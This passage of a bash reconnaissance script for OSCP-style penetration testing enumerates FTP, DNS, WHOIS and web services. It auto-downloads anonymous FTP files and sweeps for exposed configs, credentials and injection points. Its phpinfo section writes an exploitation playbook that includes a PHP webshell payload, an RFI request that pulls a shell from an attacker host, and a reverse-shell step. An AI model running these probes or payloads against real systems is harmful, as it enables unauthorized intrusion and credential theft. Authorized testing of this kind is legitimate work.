    warn "No open ports found in quick scan — check connectivity to $IP"
else
    log "Open ports (quick scan): $OPEN_PORTS"
fi

# Returns 0 if port is in OPEN_PORTS
has_port() { echo "$OPEN_PORTS" | tr ',' '\n' | grep -qx "$1"; }

# svc_scheme <port> — pick http vs https for a plaintext-HTTP-API service (Elastic,
# CouchDB, Consul, Solr, Kibana, …) by actively probing, then echo the scheme. Tries
# a TLS handshake first (curl -k over https): if the service speaks TLS, curl connects
# and returns 0 → https; if the port is plain http, the handshake fails (non-zero) →
# http. Mirrors what web_scheme does for the HTTP port loops, but by probing rather
# than reading nmap, since these services aren't always fingerprinted in the quick
# scan. On a dead/filtered port both probes fail and it defaults to http (harmless).
svc_scheme() {
    local port="$1"
    if curl -k -s -o /dev/null --max-time 5 "https://${IP}:${port}/" 2>/dev/null; then
        echo https
    else
        echo http
    fi
}

# ── Service enumeration (RE-ENTRANT function) ────────────────────────────────
# Wrapped in a function so it can run twice: once on the quick top-1000 ports for
# fast feedback, then again in Phase 4 for ports that ONLY the full -p- scan found
# (so a service on a high/non-standard port still gets the deep per-service enum,
# not just a generic banner). has_port reads $OPEN_PORTS, so the caller narrows
# OPEN_PORTS to just the new ports before the second pass.
enumerate_services() {

# ─── FTP (21) ────────────────────────────────────────────────────────────────
if has_port 21; then
    section "FTP — Port 21"
    pdir 21
    mkdir -p ./ftp

    info "Nmap FTP scripts..."
    cmd "nmap -p 21 --script ftp-anon,ftp-bounce,ftp-syst,ftp-vsftpd-backdoor -sV $IP -oA ./nmap/ftp-scripts"
    nmap -p 21 --script ftp-anon,ftp-bounce,ftp-syst,ftp-vsftpd-backdoor \
        -sV "$IP" -oA ./nmap/ftp-scripts
    log "Nmap FTP scripts → ./nmap/ftp-scripts.*"

    info "Anonymous FTP listing (curl)..."
    cmd "curl -s --max-time 10 ftp://anonymous:anonymous@${IP}/"
    curl -s --max-time 10 "ftp://anonymous:anonymous@${IP}/" \
        | tee ./ftp/anon-listing.txt || true
    log "Anonymous FTP → ./ftp/anon-listing.txt"

    # Anonymous login confirmed? curl returns a non-empty listing, or nmap's ftp-anon
    # script says so. Either signal triggers an auto-download of the whole tree — the
    # files themselves are the loot (zips/configs/source often carry creds).
    ANON_FTP=false
    [[ -s ./ftp/anon-listing.txt ]] && ANON_FTP=true
    grep -qi "ftp-anon: Anonymous FTP login allowed" ./nmap/ftp-scripts.nmap 2>/dev/null && ANON_FTP=true

    if $ANON_FTP; then
        finding "Anonymous FTP login allowed (port 21) → ./21/ftp/anon-listing.txt"
        mkdir -p ./ftp/loot
        if command -v wget &>/dev/null; then
            info "Downloading anonymous FTP tree → ./ftp/loot/ (wget -r)..."
            # -r recursive, -np stay in tree, -nH no host dir; capped so a huge or
            # hostile share can't hang the run. Binary-safe (zips download intact).
            cmd "timeout 180 wget -q -r -np -nH --tries=2 --timeout=15 -P ./ftp/loot ftp://anonymous:anonymous@${IP}/"
            timeout 180 wget -q -r -np -nH --tries=2 --timeout=15 \
                -P ./ftp/loot "ftp://anonymous:anonymous@${IP}/" 2>/dev/null || true
            DL_COUNT=$(find ./ftp/loot -type f 2>/dev/null | wc -l)
            if [[ "${DL_COUNT:-0}" -gt 0 ]]; then
                finding "Anon FTP: downloaded ${DL_COUNT} file(s) → ./21/ftp/loot/ (unzip/grep for creds)"
                log "Anon FTP loot → ./ftp/loot/ (${DL_COUNT} files)"
            else
                warn "Anon FTP login allowed but no files pulled (empty tree, write-only, or timeout)."
            fi
        else
            warn "wget not installed — pull manually: wget -r ftp://anonymous:anonymous@${IP}/ -P ./ftp/loot"
        fi
    fi
fi

# ─── SSH (22) ────────────────────────────────────────────────────────────────
if has_port 22; then
    section "SSH — Port 22"
    pdir 22

    info "Nmap SSH scripts (auth methods, algorithms)..."
    cmd "nmap -p 22 --script ssh-auth-methods,ssh2-enum-algos -sV $IP -oA ./nmap/ssh-scripts"
    nmap -p 22 --script ssh-auth-methods,ssh2-enum-algos -sV "$IP" -oA ./nmap/ssh-scripts
    log "Nmap SSH scripts → ./nmap/ssh-scripts.*"

    info "ssh-keyscan — grab host keys..."
    cmd "ssh-keyscan -t rsa,ecdsa,ed25519 $IP"
    ssh-keyscan -t rsa,ecdsa,ed25519 "$IP" 2>/dev/null | tee ./nmap/ssh-hostkeys.txt
    log "SSH host keys → ./nmap/ssh-hostkeys.txt"
fi

# ─── WHOIS / Domain Registry (43) ────────────────────────────────────────────
# A whois service is usually a custom "registry" that hands you the names and emails
# the rest of the network uses — feed hostnames into /etc/hosts + vhost passes, and
# emails/contacts into your userlists. Pure read enumeration.
if has_port 43; then
    section "WHOIS / Registry — Port 43"
    pdir 43
    mkdir -p ./whois
    if command -v whois &>/dev/null; then
        info "Querying registry (domain, wildcard, catch-all queries)..."
        for q in "$DOMAIN" "oscp.exam" "." "%" "*" "a"; do
            [[ -z "$q" ]] && continue
            echo "===== query: '$q' =====" >> ./whois/queries.txt
            cmd "whois -h $IP '$q'"
            whois -h "$IP" "$q" 2>/dev/null >> ./whois/queries.txt || true
            echo "" >> ./whois/queries.txt
        done
    else
        warn "whois client not installed — manual: whois -h $IP ${DOMAIN:-<domain>}  (or: nc $IP 43)"
    fi
    # Harvest emails (→ usernames) and hostnames (→ /etc/hosts + vhost fuzzing).
    grep -ohiE '[a-z0-9._%+-]+@[a-z0-9.-]+\.[a-z]{2,}' ./whois/queries.txt 2>/dev/null \
        | sort -u > ./whois/emails.txt
    grep -ohiE '[a-z0-9-]+(\.[a-z0-9-]+)+\.(exam|local|htb|lan|internal|com|net|org)' ./whois/queries.txt 2>/dev/null \
        | sort -u > ./whois/hostnames.txt
    log "WHOIS → ./whois/{queries,emails,hostnames}.txt"
    [[ -s ./whois/emails.txt ]]    && finding "WHOIS emails/usernames harvested (port 43) → ./43/whois/emails.txt"
    [[ -s ./whois/hostnames.txt ]] && finding "WHOIS hostnames harvested — add to /etc/hosts + vhost fuzz (port 43) → ./43/whois/hostnames.txt"
fi

# ─── SMTP (25 / 587) ─────────────────────────────────────────────────────────
for SMTP_PORT in 25 587; do
    if has_port "$SMTP_PORT"; then
        section "SMTP — Port $SMTP_PORT"
        pdir "$SMTP_PORT"
        info "Nmap SMTP scripts (user enum, commands)..."
        cmd "nmap -p $SMTP_PORT --script smtp-enum-users,smtp-commands,smtp-open-relay -sV $IP -oA ./nmap/smtp-${SMTP_PORT}-scripts"
        nmap -p "$SMTP_PORT" --script smtp-enum-users,smtp-commands,smtp-open-relay \
            -sV "$IP" -oA "./nmap/smtp-${SMTP_PORT}-scripts"
        log "Nmap SMTP → ./nmap/smtp-${SMTP_PORT}-scripts.*"
    fi
done

# ─── DNS (53) ────────────────────────────────────────────────────────────────
if has_port 53; then
    section "DNS — Port 53"
    pdir 53

    info "Nmap DNS scripts..."
    # Feed the realm to the dns-zone-transfer NSE script when we know it, so it
    # actually attempts the AXFR instead of printing "dnszonetransfer.domain argument
    # is missing" and skipping. With no domain, that skip warning is expected/benign —
    # the dig axfr below is the real attempt and only runs when $DOMAIN is set.
    local DNS_ARGS=()
    [[ -n "$DOMAIN" ]] && DNS_ARGS=(--script-args "dnszonetransfer.domain=$DOMAIN")
    cmd "nmap -p 53 --script dns-nsid,dns-recursion,dns-zone-transfer ${DNS_ARGS[*]} -sV $IP -oA ./nmap/dns-scripts"
    nmap -p 53 --script dns-nsid,dns-recursion,dns-zone-transfer "${DNS_ARGS[@]}" \
        -sV "$IP" -oA ./nmap/dns-scripts
    log "Nmap DNS → ./nmap/dns-scripts.*"

    if [[ -n "$DOMAIN" ]]; then
        info "Zone transfer attempt: dig axfr $DOMAIN @$IP"
        cmd "dig axfr $DOMAIN @$IP"
        dig axfr "$DOMAIN" @"$IP" | tee ./nmap/dns-zone-transfer.txt
        log "Zone transfer → ./nmap/dns-zone-transfer.txt"

        info "Reverse lookup..."
        cmd "host $IP"
        host "$IP" | tee ./nmap/dns-reverse.txt
    else
        warn "No domain set — skipping zone transfer. Re-run with DOMAIN if found."
    fi
fi

# ─── HTTP / HTTPS ─────────────────────────────────────────────────────────────
enum_http() {
    local PORT="$1"
    local SCHEME="$2"   # http or https
    local K_FLAG=""
    [[ "$SCHEME" == "https" ]] && K_FLAG="-k"

    local BASE_URL
    if [[ -n "$DOMAIN" ]]; then
        BASE_URL="${SCHEME}://${DOMAIN}"
        [[ "$PORT" != "80" && "$PORT" != "443" ]] && BASE_URL="${BASE_URL}:${PORT}"
    else
        BASE_URL="${SCHEME}://${IP}"
        [[ "$PORT" != "80" && "$PORT" != "443" ]] && BASE_URL="${BASE_URL}:${PORT}"
    fi

    local TAG="${SCHEME}-${PORT}"

    section "HTTP/HTTPS — ${SCHEME^^} Port $PORT ($BASE_URL)"
    pdir "$PORT"                     # all paths below now land under <port>/
    mkdir -p ./whatweb ./curl ./gobuster ./feroxbuster ./nikto \
             ./notes ./api ./ffuf-api ./cewl ./wpscan ./droopescan ./cmseek ./git-dump ./files

    # ── WhatWeb ──
    info "WhatWeb — technology identification (aggression 3, JSON log)..."
    cmd "whatweb -a 3 --log-json ./whatweb/${TAG}.json $BASE_URL"
    whatweb -a 3 --log-json "./whatweb/${TAG}.json" \
        "$BASE_URL" 2>/dev/null | tee "./whatweb/${TAG}.txt"
    log "WhatWeb → ./whatweb/${TAG}.txt + ${TAG}.json"

    # ── SSL Certificate SAN (HTTPS only) — find hostnames before vhost fuzzing ──
    if [[ "$SCHEME" == "https" ]]; then
        info "SSL certificate — extracting CN/SAN for hostname discovery..."
        cmd "openssl s_client -connect ${IP}:${PORT} </dev/null | openssl x509 -noout -text | grep -E 'CN=|DNS:'"
        openssl s_client -connect "${IP}:${PORT}" </dev/null 2>/dev/null \
            | openssl x509 -noout -text 2>/dev/null \
            | grep -E "CN=|DNS:" \
            | tee "./notes/${TAG}-cert-san.txt"
        CERT_NAMES=$(grep -oP '(?<=DNS:)[^,\s]+' "./notes/${TAG}-cert-san.txt" 2>/dev/null | sort -u | tr '\n' ' ')
        if [[ -n "$CERT_NAMES" ]]; then
            finding "Hostnames in cert SAN (${TAG}): $CERT_NAMES"
            warn "Add unknown names to /etc/hosts then re-run with DOMAIN= if needed"
        fi
        log "Cert SAN → ./notes/${TAG}-cert-san.txt"
    fi

    # ── Headers + standard files ──
    info "Headers and standard files (curl)..."
    fetch "./curl/${TAG}-headers.txt"            "$BASE_URL"                        -sI
    fetch "./curl/${TAG}-robots.txt"             "${BASE_URL}/robots.txt"           -s
    fetch "./curl/${TAG}-sitemap.txt"            "${BASE_URL}/sitemap.xml"          -s
    fetch "./curl/${TAG}-git-head.txt"           "${BASE_URL}/.git/HEAD"            -s
    fetch "./curl/${TAG}-env.txt"                "${BASE_URL}/.env"                 -s
    fetch "./curl/${TAG}-changelog.txt"          "${BASE_URL}/CHANGELOG.txt"        -s
    fetch "./curl/${TAG}-changelog-md.txt"       "${BASE_URL}/CHANGELOG.md"         -s
    fetch "./curl/${TAG}-readme.txt"             "${BASE_URL}/readme.html"          -s
    fetch "./curl/${TAG}-readme-md.txt"          "${BASE_URL}/README.md"            -s
    fetch "./curl/${TAG}-git-config.txt"         "${BASE_URL}/.git/config"          -s
    fetch "./curl/${TAG}-webconfig.txt"          "${BASE_URL}/web.config"           -s
    fetch "./curl/${TAG}-phpinfo.txt"            "${BASE_URL}/phpinfo.php"          -s
    fetch "./curl/${TAG}-wpconfig.txt"           "${BASE_URL}/wp-config.php"        -s
    fetch "./curl/${TAG}-security.txt"           "${BASE_URL}/security.txt"         -s
    fetch "./curl/${TAG}-wellknown-security.txt" "${BASE_URL}/.well-known/security.txt" -s
    fetch "./curl/${TAG}-package-json.txt"       "${BASE_URL}/package.json"         -s
    fetch "./curl/${TAG}-composer-json.txt"      "${BASE_URL}/composer.json"        -s
    log "Standard files → ./curl/${TAG}-*"

    # ── phpinfo() disclosure — upload/RCE-relevant settings + exploit leads ──
    # phpinfo.php was fetched above into ./curl/${TAG}-phpinfo.txt. ONLY act on a REAL
    # phpinfo page (the phpinfo() marker), never a saved 404 body. Pure enumeration: it
    # reads what phpinfo already discloses, records the settings that decide which
    # attacks are live, and writes MANUAL exploit steps to ./notes/ for the operator to
    # run by hand. It never executes an exploit (OSCP enum lane).
    local PHPINFO_FILE="./curl/${TAG}-phpinfo.txt"
    if grep -qi "phpinfo()" "$PHPINFO_FILE" 2>/dev/null; then
        finding "phpinfo() EXPOSED (${TAG}) → ./${PORT}/curl/${TAG}-phpinfo.txt (info disclosure)"

        # Normalise the HTML to plain "directive local master" lines for grepping.
        local PHP_PARSED="./notes/${TAG}-phpinfo-parsed.txt"
        sed -e 's/<[^>]*>/ /g' "$PHPINFO_FILE" 2>/dev/null \
            | sed -e 's/&nbsp;/ /g' -e 's/[[:space:]]\+/ /g' -e 's/^ //' -e 's/ $//' \
            > "$PHP_PARSED"

        local PHP_VER FILE_UP URL_INC URL_FOPEN TMP_DIR OPEN_BASE DISABLED DISABLED_EMPTY=false
        PHP_VER=$(grep -oiP 'PHP Version \K[0-9][0-9.]+'        "$PHP_PARSED" | head -1)
        FILE_UP=$(grep -ioP '(?<=\bfile_uploads )(On|Off)'      "$PHP_PARSED" | head -1)
        URL_INC=$(grep -ioP '(?<=\ballow_url_include )(On|Off)' "$PHP_PARSED" | head -1)
        URL_FOPEN=$(grep -ioP '(?<=\ballow_url_fopen )(On|Off)' "$PHP_PARSED" | head -1)
        if grep -qiP '\bopen_basedir no value' "$PHP_PARSED"; then
            OPEN_BASE="unset (no confinement)"
        else
            OPEN_BASE=$(grep -ioP '(?<=\bopen_basedir )\S+'     "$PHP_PARSED" | head -1)
        fi
        if grep -qiP '\bupload_tmp_dir no value' "$PHP_PARSED"; then
            TMP_DIR='(unset → system temp, e.g. /tmp or C:\Windows\Temp)'
        else
            TMP_DIR=$(grep -ioP '(?<=\bupload_tmp_dir )\S+'     "$PHP_PARSED" | head -1)
        fi
        if grep -qiP '\bdisable_functions no value' "$PHP_PARSED"; then
            DISABLED="(none)"; DISABLED_EMPTY=true
        else
            DISABLED=$(grep -iP '\bdisable_functions ' "$PHP_PARSED" | head -1 \
                | sed -E 's/.*\bdisable_functions //; s/ .*//')
        fi

        info "phpinfo: PHP ${PHP_VER:-?} | file_uploads=${FILE_UP:-?} | allow_url_include=${URL_INC:-?} | allow_url_fopen=${URL_FOPEN:-?} | upload_tmp_dir=${TMP_DIR:-?}"
        [[ -n "$PHP_VER" ]]              && finding "phpinfo: PHP ${PHP_VER} (${TAG}) → searchsploit php ${PHP_VER%.*}"
        [[ "${URL_INC,,}" == "on" ]]     && finding "phpinfo: allow_url_include=On (${TAG}) → RFI if an LFI exists (include a remote payload directly)"
        [[ "$DISABLED_EMPTY" == true ]]  && finding "phpinfo: disable_functions empty (${TAG}) → system/exec/passthru available to a dropped webshell"

        # Write the manual LFI+phpinfo race playbook (operator runs these by hand).
        cat > "./notes/${TAG}-phpinfo-lfi-rce.txt" <<EOF
phpinfo() exposed at ${BASE_URL}/phpinfo.php
PHP ${PHP_VER:-unknown} | file_uploads=${FILE_UP:-?} | allow_url_include=${URL_INC:-?} | upload_tmp_dir=${TMP_DIR:-?}
disable_functions=${DISABLED:-?} | open_basedir=${OPEN_BASE:-unset}

=== What this enables ===
phpinfo alone is information disclosure. It becomes RCE when combined with a
SEPARATE Local File Inclusion (LFI) on this host, via the well-known
"LFI With PHPInfo Assistance" race (Insomnia Security).

PRECONDITIONS:
  - file_uploads = On             [this box: ${FILE_UP:-?}]
  - a reachable phpinfo page       [yes: ${BASE_URL}/phpinfo.php]
  - a separate LFI you can reach   (?page=, ?file=, include()-style param)

=== Why it works ===
With file_uploads=On, PHP writes EVERY multipart upload to upload_tmp_dir
(${TMP_DIR:-/tmp}) as /tmp/phpXXXXXX BEFORE the target script runs any logic -
even on phpinfo.php, which does not handle uploads. phpinfo then prints the
\$_FILES tmp_name back in its output. You scrape that temp path and include() it
through the LFI before PHP deletes it at request teardown. Win that race and
your uploaded PHP executes.

=== Manual steps ===
1. Confirm an LFI exists (phpinfo by itself is NOT enough):
     curl "${BASE_URL}/index.php?page=/etc/passwd"
2. Get the public PoC offline, then run it against YOUR authorized target:
     searchsploit "LFI With PHPInfo"      # then: searchsploit -m php/webapps/<id>
     # classic script name: phpinfolfi.py (from the Insomnia paper)
3. Edit the PoC's top variables:
     LFIREQ  -> your LFI URL, with a marker where the included path goes
     payload -> a small PHP webshell body, e.g.  <?php system(\$_GET['c']); ?>
     point its phpinfo target at:  ${BASE_URL}/phpinfo.php
4. Run it. It pads the POST (large \$_REQUEST dump) so phpinfo's response is big
   and slow, which widens the race window, then brute-forces the include:
     python2 phpinfolfi.py ${IP} ${PORT} 10
5. On success you have command exec via the dropped shell:
     curl "${BASE_URL}/<dropped-shell>.php?c=id"
   then upgrade to a reverse shell.

=== Shortcut: no race needed ===
If allow_url_include=On [this box: ${URL_INC:-?}] AND you have an LFI, skip the
race entirely and include a remote payload directly (RFI):
     curl "${BASE_URL}/index.php?page=http://<your-ip>/shell.txt"

=== Also worth pulling from this phpinfo ===
  - PHP ${PHP_VER:-?}        -> searchsploit php ${PHP_VER%.*}  (version-specific bugs)
  - disable_functions: ${DISABLED:-?}   (if none, system/exec/passthru/proc_open work)
  - open_basedir: ${OPEN_BASE:-unset}   (if set, confines where a dropped shell can live)
  - Full parsed settings:   ./${PORT}/notes/${TAG}-phpinfo-parsed.txt
EOF
        [[ "${FILE_UP,,}" == "on" ]] && finding "phpinfo: file_uploads=On (${TAG}) → LFI+phpinfo race RCE possible — manual steps in ./${PORT}/notes/${TAG}-phpinfo-lfi-rce.txt"
    fi

    # ── Homepage source — credential/key grep ──
    info "Homepage source — scanning for credentials, secrets, API keys..."
    cmd "curl $K_FLAG -s $BASE_URL | grep -iE 'password|api.?key|secret|token|admin|credential|auth'"
    curl $K_FLAG -s "$BASE_URL" 2>/dev/null \
        | grep -iE "password|passwd|api.?key|secret|token|TODO|FIXME|admin|debug|credential|auth" \
        | tee "./curl/${TAG}-source-grep.txt" > /dev/null
    log "Source grep → ./curl/${TAG}-source-grep.txt"

    # ══ WEB VULN-CANDIDATE DETECTION (noisy heuristics — verify hits by hand) ══

    # ── Backup file discovery (.bak, .old, .sql, .zip, etc.) ──
    info "Backup file patterns..."
    cmd "for pattern in .bak .backup .old .orig .sql .sql.gz .sql.zip .zip .tar .tar.gz .rar -backup -old -dev -test -staging .config.bak web.config.bak; do for common in index php config database settings wordpress wp-config app web; do curl $K_FLAG -s -o /dev/null -w '%{http_code}' ${BASE_URL}/\${common}\${pattern}; done; done  (sweep → ./files/${TAG}-backup-files.txt)"
    {
        for pattern in .bak .backup .old .orig .sql .sql.gz .sql.zip .zip .tar .tar.gz .rar \
                       -backup -old -dev -test -staging .config.bak web.config.bak; do
            for common in index php config database settings wordpress wp-config app web; do
                STATUS=$(curl $K_FLAG -s -o /dev/null -w "%{http_code}" \
                    --max-time 3 "${BASE_URL}/${common}${pattern}" 2>/dev/null || echo "000")
                if [[ "$STATUS" =~ ^(200|301|302)$ ]]; then
                    echo "$STATUS  ${common}${pattern}"
                    curl $K_FLAG -s "${BASE_URL}/${common}${pattern}" > "./files/${TAG}-${common}${pattern//\//-}.txt" 2>/dev/null
                fi
            done
        done
    } | tee "./files/${TAG}-backup-files.txt" > /dev/null
    log "Backup files → ./files/${TAG}-backup-files.txt"

    # ── Configuration file discovery ──
    info "Configuration file discovery..."
    cmd "for pattern in .conf .config .cfg .ini .properties .yaml .yml .env .env.local settings.py settings.xml config.xml config.json app.config web.xml; do curl $K_FLAG -s -o /dev/null -w '%{http_code}' ${BASE_URL}/\${pattern}; done  (sweep → ./files/${TAG}-config-files.txt)"
    {
        for pattern in .conf .config .cfg .ini .properties .yaml .yml .env .env.local \
                       settings.py settings.xml config.xml config.json app.config web.xml; do
            STATUS=$(curl $K_FLAG -s -o /dev/null -w "%{http_code}" \
                --max-time 3 "${BASE_URL}/${pattern}" 2>/dev/null || echo "000")
            if [[ "$STATUS" =~ ^(200|301|302)$ ]]; then
                echo "$STATUS  $pattern"
                curl $K_FLAG -s "${BASE_URL}/${pattern}" > "./files/${TAG}-${pattern//\//-}.txt" 2>/dev/null
            fi
        done
    } | tee "./files/${TAG}-config-files.txt" > /dev/null
    log "Config files → ./files/${TAG}-config-files.txt"

    # ── Admin panel discovery ──
    info "Admin panel discovery..."
    mkdir -p ./admin-panels
    cmd "for admin_path in /admin /administrator /admin.php /admin.asp /admin/index.php /wp-admin /wp-login.php /administrator/index.php /phpmyadmin /cpanel /webdisk /webmail /manager /manager/html /jenkins /artifactory /nexus /sonar /grafana /kibana /prometheus /console /dashboard /panel /login /user/login /signin /adminpanel /backend /api/admin /api/login /sysadmin /webadmin; do curl $K_FLAG -s -o /dev/null -w '%{http_code}' ${BASE_URL}\${admin_path}; done  (sweep → ./admin-panels/${TAG}-discovered.txt)"
    {
        for admin_path in /admin /administrator /admin.php /admin.asp /admin/index.php \
                         /wp-admin /wp-login.php /administrator/index.php /phpmyadmin \
                         /cpanel /webdisk /webmail /manager /manager/html /jenkins \
                         /artifactory /nexus /sonar /grafana /kibana /prometheus \
                         /console /dashboard /panel /login /user/login /signin \
                         /adminpanel /backend /api/admin /api/login /sysadmin /webadmin; do
            STATUS=$(curl $K_FLAG -s -o /dev/null -w "%{http_code}" \
                --max-time 3 "${BASE_URL}${admin_path}" 2>/dev/null || echo "000")
            if [[ "$STATUS" =~ ^(200|301|302|401|403)$ ]]; then
                echo "$STATUS  $admin_path"
                [[ "$STATUS" == "200" ]] && curl $K_FLAG -s "${BASE_URL}${admin_path}" | head -100 \
                    > "./admin-panels/${TAG}${admin_path//\//-}.html" 2>/dev/null || true
            fi
        done
    } | tee "./admin-panels/${TAG}-discovered.txt" > /dev/null
    log "Admin panels → ./admin-panels/${TAG}-discovered.txt"

    # ── Information disclosure ──
    info "Information disclosure detection..."
    mkdir -p ./vulnerabilities
    cmd "curl $K_FLAG -s ${BASE_URL} | grep -iEo 'powered by|version|debug|exception|stack trace|at line|error:\s*[^<]+' | head -20; curl $K_FLAG -s ${BASE_URL}/nonexistent\$(date +%s).php | grep -iEo 'version|debug|error|exception|stack|line [0-9]+' | head -20; curl $K_FLAG -sI ${BASE_URL} | grep -iE 'Server|X-Powered-By|X-AspNet|X-Runtime'  (→ ./vulnerabilities/${TAG}-info-disclosure.txt)"
    {
        curl $K_FLAG -s "${BASE_URL}" | grep -iEo "powered by|version|debug|exception|stack trace|at line|error:\s*[^<]+" | head -20
        curl $K_FLAG -s "${BASE_URL}/nonexistent$(date +%s).php" | grep -iEo "version|debug|error|exception|stack|line [0-9]+" | head -20
        curl $K_FLAG -sI "${BASE_URL}" | grep -iE "Server|X-Powered-By|X-AspNet|X-Runtime"
    } | tee "./vulnerabilities/${TAG}-info-disclosure.txt" > /dev/null
    [[ -s "./vulnerabilities/${TAG}-info-disclosure.txt" ]] && finding "Info disclosure → ./vulnerabilities/${TAG}-info-disclosure.txt"

    # ── Dangerous HTTP methods ──
    info "Dangerous HTTP methods..."
    cmd "for m in PUT DELETE TRACE CONNECT OPTIONS; do curl $K_FLAG -s -X \$m -I ${BASE_URL}; done  (→ ./vulnerabilities/${TAG}-http-methods.txt)"
    {
        for method in PUT DELETE TRACE CONNECT OPTIONS; do
            RESPONSE=$(curl $K_FLAG -s -X "$method" "${BASE_URL}" -I 2>/dev/null | head -1)
            [[ ! "$RESPONSE" =~ (405|Not\ Allowed) ]] && echo "$method: $RESPONSE"
        done
    } | tee "./vulnerabilities/${TAG}-http-methods.txt" > /dev/null

    # ── SQL injection candidate parameters ──
    info "SQLi candidate parameters..."
    mkdir -p ./sqli-candidates
    cmd "curl $K_FLAG -s ${BASE_URL} | grep -oE '[?&][a-zA-Z_][a-zA-Z0-9_]*=' | sort -u  (→ ./sqli-candidates/${TAG}-params.txt)"
    curl $K_FLAG -s "${BASE_URL}" | grep -oE '[?&][a-zA-Z_][a-zA-Z0-9_]*=' | sed 's/[?&]//g; s/=$//' | sort -u \
        > "./sqli-candidates/${TAG}-params.txt" 2>/dev/null
    grep -E "^(id|user|search|query|filter|sort|page|limit|offset|category|product|article)$" \
        "./sqli-candidates/${TAG}-params.txt" 2>/dev/null | grep -q . \
        && finding "SQLi candidate params → ./sqli-candidates/${TAG}-params.txt"

    # ── Template injection (SSTI) indicators ──
    info "Template injection indicators..."
    mkdir -p ./template-injection
    cmd "for p in q search query message template text content; do curl $K_FLAG -s \"${BASE_URL}?\$p=test{{7*7}}\" | grep -o test49; done  (→ ./template-injection/${TAG}-ssti-candidates.txt)"
    {
        for param in q search query message template text content; do
            RESULT=$(curl $K_FLAG -s "${BASE_URL}?${param}=test{{7*7}}" 2>/dev/null | grep -o "test49")
            [[ -n "$RESULT" ]] && echo "FOUND: param '$param' reflects {{7*7}}=49 — possible SSTI"
        done
    } | tee "./template-injection/${TAG}-ssti-candidates.txt" > /dev/null
    [[ -s "./template-injection/${TAG}-ssti-candidates.txt" ]] && finding "SSTI candidates → ./template-injection/${TAG}-ssti-candidates.txt"

    # ── File upload endpoints ──
    info "File upload endpoints..."
    mkdir -p ./upload-endpoints
    cmd "for path in /upload /file/upload /api/upload /media/upload /attachments /files /image /images /avatar /profile /photo /gallery /document; do curl $K_FLAG -s -X POST -o /dev/null -w '%{http_code}' ${BASE_URL}\${path}; done  (→ ./upload-endpoints/${TAG}-upload-detection.txt)"
    {
        for path in /upload /file/upload /api/upload /media/upload /attachments /files \
                    /image /images /avatar /profile /photo /gallery /document; do
            STATUS=$(curl $K_FLAG -s -X POST -o /dev/null -w "%{http_code}" "${BASE_URL}${path}" --max-time 3)
            [[ "$STATUS" =~ ^(200|204|400|413|415)$ ]] && echo "FOUND: upload endpoint $path (HTTP $STATUS)"
        done
    } | tee "./upload-endpoints/${TAG}-upload-detection.txt" > /dev/null
    [[ -s "./upload-endpoints/${TAG}-upload-detection.txt" ]] && finding "Upload endpoints → ./upload-endpoints/${TAG}-upload-detection.txt"

    # ── Credential leakage ──
    # High-signal only. Anti-CSRF / session / RSS tokens are everywhere in HTML and
    # are NOT secrets, so bare "token" is gone (it was matching csrf_token and RSS
    # feed tokens) and csrf/session/rss/nonce lines are filtered out. .env bodies are
    # saved only on a real HTTP 200 — a 404 error page is not a leak.
    info "Credential leakage..."
    mkdir -p ./credential-leakage
    local CRED_RE='password|passwd|api[_-]?key|secret[_-]?key|client[_-]?secret|access[_-]?token|auth[_-]?token|aws_(access|secret)|DATABASE_URL|DB_PASS|BEGIN (RSA|OPENSSH|DSA|EC)?[[:space:]]?PRIVATE KEY|bearer[[:space:]]+[A-Za-z0-9._-]{12,}'
    local CRED_NOISE='csrf|xsrf|session|rss|nonce|antiforgery'
    local HS
    cmd "curl $K_FLAG -s ${BASE_URL} | grep -iE '<cred-regex>' | grep -viE '<noise>'; curl $K_FLAG -s ${BASE_URL}/.env  (→ ./credential-leakage/${TAG}-leakage-scan.txt)"
    {
        # Only emit the homepage section when the grep actually returns something, so a
        # no-hit scan leaves a 0-byte file that the end-of-run prune removes.
        HS=$(curl $K_FLAG -s "${BASE_URL}" | grep -iE "$CRED_RE" | grep -viE "$CRED_NOISE" | head -20)
        [[ -n "$HS" ]] && { echo "=== homepage source ==="; echo "$HS"; }
        for envf in .env .env.local; do
            code=$(curl $K_FLAG -s -o /dev/null -w '%{http_code}' --max-time 5 "${BASE_URL}/${envf}" 2>/dev/null || echo 000)
            if [[ "$code" == "200" ]]; then
                echo "=== ${envf} (HTTP 200) ==="
                curl $K_FLAG -s "${BASE_URL}/${envf}"
            fi
        done
    } | tee "./credential-leakage/${TAG}-leakage-scan.txt" > /dev/null
    # Count surviving high-signal lines (robust: `grep -vq` can mis-exit on empty input).
    local CRED_HITS
    CRED_HITS=$(grep -iE "$CRED_RE" "./credential-leakage/${TAG}-leakage-scan.txt" 2>/dev/null \
        | grep -viE "$CRED_NOISE" | grep -c . || true)
    [[ "${CRED_HITS:-0}" -gt 0 ]] \
        && finding "Possible credential leakage → ./credential-leakage/${TAG}-leakage-scan.txt"

    # ── Directory listing ──
    info "Directory listing..."
    mkdir -p ./directory-listing
    cmd "for dir in / /upload /backup /old /test /dev /config /src /source /code /files; do curl $K_FLAG -s ${BASE_URL}\${dir}/ | grep -E 'Index of|<title>Directory'; done  (→ ./directory-listing/${TAG}-listing-detection.txt)"
    {
        for dir in / /upload /backup /old /test /dev /config /src /source /code /files; do
            RESPONSE=$(curl $K_FLAG -s "${BASE_URL}${dir}/" 2>/dev/null)
            [[ "$RESPONSE" =~ (Index\ of|\<title\>Directory) ]] && echo "FOUND: directory listing at ${dir}/"
        done
    } | tee "./directory-listing/${TAG}-listing-detection.txt" > /dev/null
    [[ -s "./directory-listing/${TAG}-listing-detection.txt" ]] && finding "Directory listing → ./directory-listing/${TAG}-listing-detection.txt"

    # ── XXE candidate endpoints ──
    info "XXE candidate endpoints..."
    mkdir -p ./xxe-candidates
    cmd "for endpoint in /api /soap /service /upload /parse /convert /process; do curl $K_FLAG -s -X POST ${BASE_URL}\${endpoint} -H 'Content-Type: application/xml' -d '<?xml version=\"1.0\"?><test>1</test>'; done  (→ ./xxe-candidates/${TAG}-xxe-detection.txt)"
    {
        for endpoint in /api /soap /service /upload /parse /convert /process; do
            RESPONSE=$(curl $K_FLAG -s -X POST "${BASE_URL}${endpoint}" \
                -H "Content-Type: application/xml" -d '<?xml version="1.0"?><test>1</test>' --max-time 3 2>/dev/null)
            [[ "$RESPONSE" =~ (xml|error|test) ]] && echo "FOUND: potential XXE endpoint $endpoint"
        done
    } | tee "./xxe-candidates/${TAG}-xxe-detection.txt" > /dev/null
    [[ -s "./xxe-candidates/${TAG}-xxe-detection.txt" ]] && finding "XXE candidates → ./xxe-candidates/${TAG}-xxe-detection.txt"

